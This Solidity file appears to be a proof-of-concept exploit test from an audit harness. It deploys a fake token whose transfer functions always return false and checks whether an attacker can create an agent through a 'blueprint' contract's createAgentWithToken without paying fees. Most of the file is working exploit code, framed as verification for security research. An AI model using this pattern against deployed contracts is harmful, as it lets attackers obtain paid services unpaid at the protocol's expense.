// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L08_r2 {
    string public name = "FalseReturn";
    string public symbol = "FALSE";
    uint8 public decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return false;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return false;
    }
}

contract Exploit_9015_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));

        FalseReturnToken_9015_L08_r2 token = new FalseReturnToken_9015_L08_r2();
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = bytes32(uint256(0x1234));
        bool succeeded;
        bytes32 requestID;

        vm.prank(attacker);
        try blueprint.createAgentWithToken(
            pid,
            "proposal",
            address(0),
            "server",
            address(token)
        ) returns (bytes32 rid) {
            succeeded = true;
            requestID = rid;
        } catch {
            succeeded = false;
        }

        // Harmful outcome: unpaid agent creation must succeed for the claim to hold.
        assertTrue(succeeded, "unpaid createAgentWithToken reverted: SafeERC20 checks return value");
        assertTrue(requestID != bytes32(0), "unpaid createAgentWithToken did not succeed");
        assertEq(token.balanceOf(feeWallet), 0, "fee wallet unexpectedly received tokens");
    }
}

